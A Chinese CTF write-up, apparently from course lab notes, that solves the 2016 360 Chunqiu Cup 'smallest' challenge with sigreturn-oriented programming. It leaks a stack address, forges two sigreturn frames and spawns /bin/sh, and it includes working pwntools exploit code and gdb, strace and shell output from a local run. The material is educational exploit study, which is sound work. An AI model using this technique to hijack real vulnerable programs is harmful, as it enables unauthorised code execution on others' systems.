# SROP（2016 360 春秋杯 smallest）

> 高级 ROP。样本只有 `read(0, rsp, 0x400); ret`，没有 libc。利用 `read` 的返回值把 `rax` 设为 15，伪造 sigreturn frame，先 `read` 写第二帧，再 `execve("/bin/sh", 0, 0)`。

## 1. 题目与来源

- 教程：[CTF Wiki · 高级 ROP · SROP](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/)
- 样本：`ctf-wiki/ctf-challenges` 仓库 `pwn/linux/user-mode/stackoverflow/srop/2016-360春秋杯-srop/`，commit `18d67d158d0729fca20597723c763f475f7968cd`。
- 上游还带一个 `small.py`（Python 2 写法），只作参考；本地 [`exploit.py`](exploit.py) 是按 Python 3 + pwntools 4.15 重写的。

| 文件 | 大小 | SHA-256 |
| --- | ---: | --- |
| [`smallest`](smallest) | 408 | `a8d58b7f5d884af50ea57c4e2f9b7b61d54493bf7a7a4984a45b99621c618e68` |

## 2. 样本与防护

```text
smallest: ELF 64-bit LSB executable, x86-64, statically linked, stripped
```

| 项目 | 结果 |
| --- | --- |
| Arch | amd64-64-little |
| RELRO | No RELRO |
| Stack | No canary found |
| NX | NX enabled |
| PIE | No PIE (0x400000) |

全部代码只有 6 条指令：

```asm
4000b0: xor    %rax,%rax
4000b3: mov    $0x400,%edx
4000b8: mov    %rsp,%rsi
4000bb: mov    %rax,%rdi
4000be: syscall
4000c0: ret
```

`start = 0x4000b0`，`syscall; ret = 0x4000be`，`start+3 = 0x4000b3`（跳过 `xor rax,rax`）。程序先 `read(0, rsp, 0x400)`，然后 `ret`，返回地址就在刚读入的栈数据里。

## 3. SROP 原理

内核投递信号时，会把寄存器上下文和 signal 信息压到用户栈上，形成 Signal Frame；`rt_sigreturn` 会按这个 frame 恢复所有寄存器，包括 `rip`、`rsp`。内核不记录 frame 是否由真实信号产生，所以只要栈可控就能伪造；但恢复前仍会检查段寄存器、CS/SS、fpstate 等基本字段，伪造的 frame 必须能通过这些检查。

x86-64 的 `rt_sigreturn` 系统调用号是 15。`read` 的返回值就是读到的字节数，因此：

- 让某次 `read` 只读到 15 字节，`rax = 15`；
- 紧接着 `ret` 到 `syscall; ret`，就会执行 `rt_sigreturn`；
- 此时 `rsp` 指向伪造的 frame，内核按 frame 恢复寄存器。

## 4. 三段链

### 4.1 泄漏栈地址

先发送三个 `start` 地址，让程序连续 `read; ret`；第二次 `start` 的 `read` 只发 1 字节 `0xb3`，把下一个返回地址的低字节改成 `0xb3`，即 `start+3`，同时 `read` 返回 1 → `rax=1`。

`start+3` 执行 `write(1, rsp, 0x400)`，把栈内容打印出来。前 8 字节是第三个 `start`，紧接着的 8 字节是一个栈指针：

```text
leak[0:8]  = 0x4000b0
leak[8:16] = 0x7ffeed113725   <- stack_addr
```

这个 `stack_addr` 是后面写第二帧和 `"/bin/sh"` 的地方。

### 4.2 第一帧：`read(0, stack_addr, 0x400)`

```python
frame_read = SigreturnFrame()
frame_read.rax = constants.SYS_read   # 0
frame_read.rdi = 0
frame_read.rsi = stack_addr
frame_read.rdx = 0x400
frame_read.rsp = stack_addr
frame_read.rip = SYSCALL_RET
```

布置好后，发 15 字节触发 `rt_sigreturn`。恢复后执行 `read(0, stack_addr, 0x400)`，把第二帧写进去。

### 4.3 第二帧：`execve("/bin/sh", 0, 0)`

```python
frame_exec = SigreturnFrame()
frame_exec.rax = constants.SYS_execve  # 59
frame_exec.rdi = stack_addr + 0x140
frame_exec.rsi = 0
frame_exec.rdx = 0
frame_exec.rsp = stack_addr
frame_exec.rip = SYSCALL_RET
```

`"/bin/sh"` 放在 `stack_addr + 0x140`，再发 15 字节触发第二次 `rt_sigreturn`，执行 `execve`。

**偏移注意**：pwntools 4.15 的 `SigreturnFrame` 是 304 字节，第二帧从 `stack_addr+16` 开始，到 `+320` 结束；字符串必须放在 `0x140`。教程中的 `0x120` 是按更短的 frame 写的，直接套用会让 `rdi` 指到 frame 内部的零字节，`execve` 实际执行的是空字符串，返回 `ENOENT`。

## 5. exploit.py

```python
p.send(p64(START) * 3)
time.sleep(0.2)
p.send(b'\xb3')

leak = p.recvn(0x400)
stack_addr = u64(leak[8:16])

p.send(p64(START) + b'a' * 8 + bytes(frame_read))
time.sleep(0.2)
p.send(p64(SYSCALL_RET) + bytes(frame_read)[:7])

payload2 = (p64(START) + b'b' * 8 + bytes(frame_exec)).ljust(0x140, b'\x00')
payload2 += b'/bin/sh\x00'
p.send(payload2)
time.sleep(0.2)
p.send(p64(SYSCALL_RET) + bytes(frame_exec)[:7])
```

15 字节的写法是 `p64(SYSCALL_RET) + bytes(frame)[:7]`：前 8 字节是返回地址，后 7 字节正好补回被这次 `read` 覆盖的 frame 开头，避免破坏 `uc_flags`。

## 6. 实测

### 6.1 `rax=15` 的触发点

用 15 字节输入 `p64(0x4000be) + b'\x00'*7`，在第二次命中断点时：

```text
Breakpoint at 0x4000be
rax = 0xf
rsp = 0x7fffffffdbd8
rip = 0x4000be
```

`read` 返回 15，`ret` 到 `syscall; ret`，`rax=15`，`rsp` 指向 frame。

### 6.2 完整链

`strace` 只过滤 `rt_sigreturn` 和 `execve`：

```text
rt_sigreturn({mask=[]})        = 0
rt_sigreturn({mask=[]})        = 59
execve("/bin/sh", NULL, NULL)  = 0
```

第一次 sigreturn 恢复 `rax=0`（read），第二次恢复 `rax=59`（execve），路径是 `"/bin/sh"`。

### 6.3 shell

```text
[*] stack leak = 0x7ffe492b2f46
$ id
uid=1000(jyl1st) gid=1000(jyl1st) ...
$ pwd
/mnt/e/课程/.../labs/advanced/srop
$ whoami
jyl1st
```

栈地址随 ASLR 每次不同，但 `start`、`syscall_ret` 是固定的。

## 7. 结论与局限

- SROP 不依赖 libc 和 ROP gadget 链，只依赖一个 `syscall` 和可控栈；`read` 的返回值就能设置 `rax`。
- 本题是静态、无 libc 的样本，因此没有 libc 版本问题；代价是需要先泄漏栈地址，才能把第二帧写到已知位置。
- frame 的布局和 pwntools 版本有关：本机 `SigreturnFrame` 为 304 字节，字符串偏移要用 `0x140`。
- 只在本机 WSL 验证，未对远程环境复现。

## 8. 截图

截图放在 `screenshots/` 下：

| 文件 | 内容 |
| --- | --- |
| [`screenshots/srop_01_checksec.png`](screenshots/srop_01_checksec.png) | `file`、`checksec`、`objdump -d` 的 6 条指令 |
| [`screenshots/srop_02_leak_and_shell.png`](screenshots/srop_02_leak_and_shell.png) | `exploit.py` 输出的 `stack leak`，以及 shell 里 `id`、`pwd`、`whoami` |
| [`screenshots/srop_03_sigreturn.png`](screenshots/srop_03_sigreturn.png) | gdb 在 `0x4000be` 第二次命中，`rax=0xf`，`rsp` 指向 frame |
